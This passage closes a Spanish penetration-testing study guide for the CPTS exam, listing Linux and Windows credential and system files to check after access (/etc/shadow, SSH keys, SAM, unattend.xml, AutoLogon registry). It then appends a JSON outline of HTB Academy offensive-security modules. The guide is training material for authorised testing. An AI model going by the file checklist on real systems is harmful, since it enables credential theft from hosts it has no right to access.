/etc/shadow                           # Hashes (si legible = jackpot)
/etc/crontab y /var/spool/cron/       # Cron jobs
/home/*/.ssh/                         # SSH keys
/home/*/.bash_history                 # Historial de comandos
/opt/ y /srv/                         # Aplicaciones custom
/var/www/html/                        # Webroot (archivos de config)
/tmp/ y /dev/shm/                     # Archivos temporales
/etc/exports                          # NFS shares (no_root_squash = privesc)
```

### Windows — archivos y rutas que siempre revisar

```
C:\Users\<user>\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
C:\inetpub\wwwroot\web.config
C:\Windows\Panther\unattend.xml
C:\Windows\System32\config\SAM (si accesible como backup)
C:\ProgramData\                       # Configs de aplicaciones
C:\Users\<user>\Desktop\              # Archivos del usuario
C:\Users\<user>\Documents\            # Documentos
HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon  # AutoLogon
```

---

_Esta guía cubre los fundamentos que necesitas para el CPTS con estas tres herramientas. Practica en HTB Academy y en máquinas de HTB hasta que los comandos sean naturales. La velocidad y la intuición vienen con la práctica._


```json
[
  {
    "module": "Network Enumeration with Nmap",
    "sections": [
      {
        "section": "Host Enumeration",
        "subsections": [
          "Host Discovery",
          "Host and Port Scanning",
          "Saving the Results",
          "Service Enumeration",
          "Nmap Scripting Engine",
          "Performance"
        ]
      },
      {
        "section": "Bypass Security Measures",
        "subsections": [
          "Firewall and IDS/IPS Evasion",
          "Firewall and IDS/IPS Evasion - Easy Lab",
          "Firewall and IDS/IPS Evasion - Medium Lab",
          "Firewall and IDS/IPS Evasion - Hard Lab"
        ]
      }
    ]
  },
  {
    "module": "Footprinting",
    "sections": [
      {
        "section": "Introduction",
        "subsections": [
          "Enumeration Principles",
          "Enumeration Methodology"
        ]
      },
      {
        "section": "Infrastructure Based Enumeration",
        "subsections": [
          "Domain Information",
          "Cloud Resources",
          "Staff"
        ]
      },
      {
        "section": "Host Based Enumeration",
        "subsections": [
          "FTP",
          "SMB",
          "NFS",
          "DNS",
          "SMTP",
          "IMAP / POP3",
          "SNMP",
          "MySQL",
          "MSSQL",
          "Oracle TNS",
          "IPMI"
        ]
      },
      {
        "section": "Remote Management Protocols",
        "subsections": [
          "Linux Remote Management Protocols",
          "Windows Remote Management Protocols"
        ]
      }
    ]
  },
  {
    "module": "Information Gathering - Web Edition",
    "sections": [
      {
        "section": "WHOIS",
        "subsections": [
          "WHOIS",
          "Utilizing WHOIS"
        ]
      },
      {
        "section": "DNS & Subdomains",
        "subsections": [
          "DNS",
          "Digging DNS",
          "Subdomains",
          "Subdomain Bruteforcing",
          "DNS Zone Transfers",
          "Virtual Hosts",
          "Certificate Transparency Logs"
        ]
      },
      {
        "section": "Fingerprinting",
        "subsections": [
          "Fingerprinting"
        ]
      },
      {
        "section": "Crawling",
        "subsections": [
          "Crawling",
          "robots.txt",
          "Well-Known URIs",
          "Creepy Crawlies"
        ]
      },
      {
        "section": "Search Engine Discovery",
        "subsections": [
          "Search Engine Discovery"
        ]
      },
      {
        "section": "Web Archives",
        "subsections": [
          "Web Archives"
        ]
      },
      {
        "section": "Automating Recon",
        "subsections": [
          "Automating Recon"
        ]
      }
    ]
  },
  {
    "module": "File Transfers",
    "sections": [
      {
        "section": "File Transfer Methods",
        "subsections": [
          "Windows File Transfer Methods",
          "Linux File Transfer Methods",
          "Transferring Files with Code",
          "Miscellaneous File Transfer Methods",
          "Protected File Transfers",
          "Catching Files over HTTP/S",
          "Living off The Land"
        ]
      },
      {
        "section": "Detect or Be Detected",
        "subsections": [
          "Detection",
          "Evading Detection"
        ]
      }
    ]
  },
  {
    "module": "Shells & Payloads",
    "sections": [
      {
        "section": "Shell Basics",
        "subsections": [
          "Anatomy of a Shell",
          "Bind Shells",
          "Reverse Shells"
        ]
      },
      {
        "section": "Payloads",
        "subsections": [
          "Introduction to Payloads",
          "Automating Payloads & Delivery with Metasploit",
          "Crafting payloads with MSFvenom"
        ]
      },
      {
        "section": "Windows Shells",
        "subsections": [
          "Infiltrating Windows"
        ]
      },
      {
        "section": "NIX Shells",
        "subsections": [
          "Infiltrating Unix/Linux",
          "Spawning Interactive Shells"
        ]
      },
      {
        "section": "Web Shells",
        "subsections": [
          "Introduction to Web Shells",
          "Laudanum, One Webshell to Rule Them All",
          "Antak Webshell",
          "PHP Web Shells"
        ]
      }
    ]
  },
  {
    "module": "Using the Metasploit Framework",
    "sections": [
      {
        "section": "MSF Components",
        "subsections": [
          "Modules",
          "Targets",
          "Payloads",
          "Encoders",
          "Databases",
          "Plugins & Mixins"
        ]
      },
      {
        "section": "MSF Sessions",
        "subsections": [
          "Sessions & Jobs",
          "Meterpreter"
        ]
      },
      {
        "section": "Additional Features",
        "subsections": [
          "Writing & Importing Modules",
          "Introduction to MSFVenom",
          "Firewall and IDS/IPS evasion",
          "Metasploit-Framework Updates - August 2020"
        ]
      }
    ]
  },
  {
    "module": "Password Attacks",
    "sections": [
      {
        "section": "Password Cracking Techniques",
        "subsections": [
          "Introduction to Password Cracking",
          "Introduction to John The Ripper",
          "Introduction to Hashcat",
          "Writing Custom Wordlists and Rules",
          "Cracking Protected Files",
          "Cracking Protected Archives"
        ]
      },
      {
        "section": "Remote Password Attacks",
        "subsections": [
          "Network Services",
          "Spraying, Stuffing, and Defaults"
        ]
      },
      {
        "section": "Extracting Passwords from Windows Systems",
        "subsections": [
          "Windows Authentication Process",
          "Attacking SAM, SYSTEM, and SECURITY",
          "Attacking LSASS",
          "Attacking Windows Credential Manager",
          "Attacking Active Directory and NTDS.dit",
          "Credential Hunting in Windows"
        ]
      },
      {
        "section": "Extracting Passwords from Linux Systems",
        "subsections": [
          "Linux Authentication Process",
          "Credential Hunting in Linux"
        ]
      },
      {
        "section": "Extracting Passwords from the Network",
        "subsections": [
          "Credential Hunting in Network Traffic",
          "Credential Hunting in Network Shares"
        ]
      },
      {
        "section": "Windows Lateral Movement Techniques",
        "subsections": [
          "Pass the Hash (PtH)",
          "Pass the Ticket (PtT) from Windows",
          "Pass the Ticket (PtT) from Linux",
          "Pass the Certificate"
        ]
      },
      {
        "section": "Password Management",
        "subsections": [
          "Password Policies",
          "Password Managers"
        ]
      }
    ]
  },
  {
    "module": "Attacking Common Services",
    "sections": [
      {
        "section": "Protocol Specific Attacks",
        "subsections": [
          "The Concept of Attacks",
          "Service Misconfigurations",
          "Finding Sensitive Information"
        ]
      },
      {
        "section": "FTP",
        "subsections": [
          "Attacking FTP",
          "Latest FTP Vulnerabilities"
        ]
      },
      {
        "section": "SMB",
        "subsections": [
          "Attacking SMB",
          "Latest SMB Vulnerabilities"
        ]
      },
      {
        "section": "SQL Databases",
        "subsections": [
          "Attacking SQL Databases",
          "Latest SQL Vulnerabilities"
        ]
      },
      {
        "section": "RDP",
        "subsections": [
          "Attacking RDP",
          "Latest RDP Vulnerabilities"
        ]
      },
      {
        "section": "DNS",
        "subsections": [
          "Attacking DNS",
          "Latest DNS Vulnerabilities"
        ]
      },
      {
        "section": "SMTP",
        "subsections": [
          "Attacking Email Services",
          "Latest Email Service Vulnerabilities"
        ]
      }
    ]
  },
  {
    "module": "Active Directory Enumeration & Attacks",
    "sections": [
      {
        "section": "Setting The Stage",
        "subsections": [
          "Introduction to Active Directory Enumeration & Attacks",
          "Tools Of The Trade",
          "Scenario"
        ]
      },
      {
        "section": "Initial Enumeration",
        "subsections": [
          "External Recon and Enumeration Principles",
          "Initial Enumeration of the Domain"
        ]
      },
      {
        "section": "Sniffing out a Foothold",
        "subsections": [
          "LLMNR/NBT-NS Poisoning - from Linux",
          "LLMNR/NBT-NS Poisoning - from Windows"
        ]
      },
      {
        "section": "Sighting In, Hunting For A User",
        "subsections": [
          "Password Spraying Overview",
          "Enumerating & Retrieving Password Policies",
          "Password Spraying - Making a Target User List"
        ]
      },
      {
        "section": "Spray Responsibly",
        "subsections": [
          "Internal Password Spraying - from Linux",
          "Internal Password Spraying - from Windows"
        ]
      },
      {
        "section": "Deeper Down the Rabbit Hole",
        "subsections": [
          "Enumerating Security Controls",
          "Credentialed Enumeration - from Linux",
          "Credentialed Enumeration - from Windows",
          "Living Off the Land"
        ]
      },
      {
        "section": "Cooking with Fire",
        "subsections": [
          "Kerberoasting - from Linux",
          "Kerberoasting - from Windows"
        ]
      },
      {
        "section": "An ACE in the Hole",
        "subsections": [
          "Access Control List (ACL) Abuse Primer",
          "ACL Enumeration",
          "ACL Abuse Tactics",
          "DCSync"
        ]
      },
      {
        "section": "Stacking The Deck",
        "subsections": [
          "Privileged Access",
          "Kerberos Double Hop Problem",
          "Bleeding Edge Vulnerabilities",
          "Miscellaneous Misconfigurations"
        ]
      },
      {
        "section": "Why So Trusting?",
        "subsections": [
          "Domain Trusts Primer",
          "Attacking Domain Trusts - Child -> Parent Trusts - from Windows",
          "Attacking Domain Trusts - Child -> Parent Trusts - from Linux"
        ]
      },
      {
        "section": "Breaking Down Boundaries",
        "subsections": [
          "Attacking Domain Trusts - Cross-Forest Trust Abuse - from Windows",
          "Attacking Domain Trusts - Cross-Forest Trust Abuse - from Linux"
        ]
      },
      {
        "section": "Defensive Considerations",
        "subsections": [
          "Hardening Active Directory",
          "Additional AD Auditing Techniques"
        ]
      }
    ]
  },
  {
    "module": "Using Web Proxies",
    "sections": [
      {
        "section": "Web Proxy",
        "subsections": [
          "Proxy Setup",
          "Intercepting Web Requests",
          "Intercepting Responses",
          "Automatic Modification",
          "Repeating Requests",
          "Encoding/Decoding",
          "Proxying Tools"
        ]
      },
      {
        "section": "Web Fuzzer",
        "subsections": [
          "Burp Intruder",
          "ZAP Fuzzer"
        ]
      },
      {
        "section": "Web Scanner",
        "subsections": [
          "Burp Scanner",
          "ZAP Scanner",
          "Extensions"
        ]
      }
    ]
  },
  {
    "module": "Attacking Web Applications with Ffuf",
    "sections": [
      {
        "section": "Basic Fuzzing",
        "subsections": [
          "Directory Fuzzing",
          "Page Fuzzing",
          "Recursive Fuzzing"
        ]
      },
      {
        "section": "Domain Fuzzing",
        "subsections": [
          "DNS Records",
          "Sub-domain Fuzzing",
          "Vhost Fuzzing",
          "Filtering Results"
        ]
      },
      {
        "section": "Parameter Fuzzing",
        "subsections": [
          "Parameter Fuzzing - GET",
          "Parameter Fuzzing - POST",
          "Value Fuzzing"
        ]
      }
    ]
  },
  {
    "module": "Login Brute Forcing",
    "sections": [
      {
        "section": "Brute Force Attacks",
        "subsections": [
          "Brute Force Attacks",
          "Dictionary Attacks",
          "Hybrid Attacks"
        ]
      },
      {
        "section": "Hydra",
        "subsections": [
          "Hydra",
          "Basic HTTP Authentication",
          "Login Forms"
        ]
      },
      {
        "section": "Medusa",
        "subsections": [
          "Medusa",
          "Web Services"
        ]
      },
      {
        "section": "Custom Wordlists",
        "subsections": [
          "Custom Wordlists"
        ]
      }
    ]
  },
  {
    "module": "SQL Injection Fundamentals",
    "sections": [
      {
        "section": "Databases",
        "subsections": [
          "Intro to Databases",
          "Types of Databases"
        ]
      },
      {
        "section": "MySQL",
        "subsections": [
          "Intro to MySQL",
          "SQL Statements",
          "Query Results",
          "SQL Operators"
        ]
      },
      {
        "section": "SQL Injections",
        "subsections": [
          "Intro to SQL Injections",
          "Subverting Query Logic",
          "Using Comments",
          "Union Clause",
          "Union Injection"
        ]
      },
      {
        "section": "Exploitation",
        "subsections": [
          "Database Enumeration",
          "Reading Files",
          "Writing Files"
        ]
      }
    ]
  },
  {
    "module": "SQLMap Essentials",
    "sections": [
      {
        "section": "Building Attacks",
        "subsections": [
          "Running SQLMap on an HTTP Request",
          "Handling SQLMap Errors",
          "Attack Tuning"
        ]
      },
      {
        "section": "Database Enumeration",
        "subsections": [
          "Database Enumeration",
          "Advanced Database Enumeration"
        ]
      },
      {
        "section": "Advanced SQLMap Usage",
        "subsections": [
          "Bypassing Web Application Protections",
          "OS Exploitation"
        ]
      }
    ]
  },
  {
    "module": "Cross-Site Scripting (XSS)",
    "sections": [
      {
        "section": "XSS Basics",
        "subsections": [
          "Intro to XSS",
          "Stored XSS",
          "Reflected XSS",
          "DOM XSS",
          "XSS Discovery"
        ]
      },
      {
        "section": "XSS Attacks",
        "subsections": [
          "Defacing",
          "Phishing",
          "Session Hijacking"
        ]
      }
    ]
  },
  {
    "module": "File Inclusion",
    "sections": [
      {
        "section": "File Disclosure",
        "subsections": [
          "Local File Inclusion (LFI)",
          "Basic Bypasses",
          "PHP Filters"
        ]
      },
      {
        "section": "Remote Code Execution",
        "subsections": [
          "PHP Wrappers",
          "Remote File Inclusion (RFI)",
          "LFI and File Uploads",
          "Log Poisoning"
        ]
      },
      {
        "section": "Automation and Prevention",
        "subsections": [
          "Automated Scanning",
          "File Inclusion Prevention"
        ]
      }
    ]
  },
  {
    "module": "File Upload Attacks",
    "sections": [
      {
        "section": "Basic Exploitation",
        "subsections": [
          "Absent Validation",
          "Upload Exploitation"
        ]
      },
      {
        "section": "Bypassing Filters",
        "subsections": [
          "Client-Side Validation",
          "Blacklist Filters",
          "Whitelist Filters",
          "Type Filters"
        ]
      },
      {
        "section": "Other Upload Attacks",
        "subsections": [
          "Limited File Uploads",
          "Other Upload Attacks"
        ]
      }
    ]
  },
  {
    "module": "Command Injections",
    "sections": [
      {
        "section": "Exploitation",
        "subsections": [
          "Detection",
          "Injecting Commands",
          "Other Injection Operators"
        ]
      },
      {
        "section": "Filter Evasion",
        "subsections": [
          "Identifying Filters",
          "Bypassing Space Filters",
          "Bypassing Other Blacklisted Characters",
          "Bypassing Blacklisted Commands",
          "Advanced Command Obfuscation",
          "Evasion Tools"
        ]
      }
    ]
  },
  {
    "module": "Web Attacks",
    "sections": [
      {
        "section": "HTTP Verb Tampering",
        "subsections": [
          "Intro to HTTP Verb Tampering",
          "Bypassing Basic Authentication",
          "Bypassing Security Filters",
          "Verb Tampering Prevention"
        ]
      },
      {
        "section": "Insecure Direct Object References (IDOR)",
        "subsections": [
          "Intro to IDOR",
          "Identifying IDORs",
          "Mass IDOR Enumeration",
          "Bypassing Encoded References",
          "IDOR in Insecure APIs",
          "Chaining IDOR Vulnerabilities",
          "IDOR Prevention"
        ]
      },
      {
        "section": "XML External Entity (XXE) Injection",
        "subsections": [
          "Intro to XXE",
          "Local File Disclosure",
          "Advanced File Disclosure",
          "Blind Data Exfiltration",
          "XXE Prevention"
        ]
      }
    ]
  },
  {
    "module": "Attacking Common Applications",
    "sections": [
      {
        "section": "Setting the Stage",
        "subsections": [
          "Introduction to Attacking Common Applications",
          "Application Discovery & Enumeration"
        ]
      },
      {
        "section": "Content Management Systems (CMS)",
        "subsections": [
          "WordPress - Discovery & Enumeration",
          "Attacking WordPress",
          "Joomla - Discovery & Enumeration",
          "Attacking Joomla",
          "Drupal - Discovery & Enumeration",
          "Attacking Drupal"
        ]
      },
      {
        "section": "Servlet Containers/Software Development",
        "subsections": [
          "Tomcat - Discovery & Enumeration",
          "Attacking Tomcat",
          "Jenkins - Discovery & Enumeration",
          "Attacking Jenkins"
        ]
      },
      {
        "section": "Infrastructure/Network Monitoring Tools",
        "subsections": [
          "Splunk - Discovery & Enumeration",
          "Attacking Splunk",
          "PRTG Network Monitor"
        ]
      },
      {
        "section": "Customer Service Mgmt & Configuration Management",
        "subsections": [
          "osTicket",
          "Gitlab - Discovery & Enumeration",
          "Attacking GitLab"
        ]
      },
      {
        "section": "Common Gateway Interfaces",
        "subsections": [
          "Attacking Tomcat CGI",
          "Attacking CGI Applications - Shellshock"
        ]
      },
      {
        "section": "Thick Client Applications",
        "subsections": [
          "Attacking Thick Client Applications",
          "Exploiting Web Vulnerabilities in Thick-Client Applications"
        ]
      },
      {
        "section": "Miscellaneous Applications",
        "subsections": [
          "ColdFusion - Discovery & Enumeration",
          "Attacking ColdFusion",
          "IIS Tilde Enumeration",
          "Attacking LDAP",
          "Web Mass Assignment Vulnerabilities",
          "Attacking Applications Connecting to Services",
          "Other Notable Applications"
        ]
      }
    ]
  },
  {
    "module": "Linux Privilege Escalation",
    "sections": [
      {
        "section": "Information Gathering",
        "subsections": [
          "Environment Enumeration",
          "Linux Services & Internals Enumeration",
          "Credential Hunting"
        ]
      },
      {
        "section": "Environment-based Privilege Escalation",
        "subsections": [
          "Path Abuse",
          "Wildcard Abuse",
          "Escaping Restricted Shells"
        ]
      },
      {
        "section": "Permissions-based Privilege Escalation",
        "subsections": [
          "Special Permissions",
          "Sudo Rights Abuse",
          "Privileged Groups",
          "Capabilities"
        ]
      },
      {
        "section": "Service-based Privilege Escalation",
        "subsections": [
          "Vulnerable Services",
          "Cron Job Abuse",
          "LXD",
          "Docker",
          "Kubernetes",
          "Logrotate",
          "Miscellaneous Techniques"
        ]
      },
      {
        "section": "Linux Internals-based Privilege Escalation",
        "subsections": [
          "Kernel Exploits",
          "Shared Libraries",
          "Shared Object Hijacking",
          "Python Library Hijacking"
        ]
      },
      {
        "section": "Recent 0-Days",
        "subsections": [
          "Sudo",
          "Polkit",
          "Dirty Pipe",
          "Netfilter"
        ]
      }
    ]
  },
  {
    "module": "Windows Privilege Escalation",
    "sections": [
      {
        "section": "Introduction",
        "subsections": [
          "Introduction to Windows Privilege Escalation",
          "Useful Tools"
        ]
      },
      {
        "section": "Getting the Lay of the Land",
        "subsections": [
          "Situational Awareness",
          "Initial Enumeration",
          "Communication with Processes"
        ]
      },
      {
        "section": "Windows User Privileges",
        "subsections": [
          "Windows Privileges Overview",
          "SeImpersonate and SeAssignPrimaryToken",
          "SeDebugPrivilege",
          "SeTakeOwnershipPrivilege"
        ]
      },
      {
        "section": "Windows Group Privileges",
        "subsections": [
          "Windows Built-in Groups",
          "Event Log Readers",
          "DnsAdmins",
          "Hyper-V Administrators",
          "Print Operators",
          "Server Operators"
        ]
      },
      {
        "section": "Attacking the OS",
        "subsections": [
          "User Account Control",
          "Weak Permissions",
          "Kernel Exploits",
          "Vulnerable Services",
          "DLL Injection"
        ]
      },
      {
        "section": "Credential Theft",
        "subsections": [
          "Credential Hunting",
          "Other Files",
          "Further Credential Theft"
        ]
      },
      {
        "section": "Restricted Environments",
        "subsections": [
          "Citrix Breakout"
        ]
      },
      {
        "section": "Additional Techniques",
        "subsections": [
          "Interacting with Users",
          "Pillaging",
          "Miscellaneous Techniques"
        ]
      },
      {
        "section": "Dealing with End of Life Systems",
        "subsections": [
          "Legacy Operating Systems",
          "Windows Server",
          "Windows Desktop Versions"
        ]
      }
    ]
  }
]
```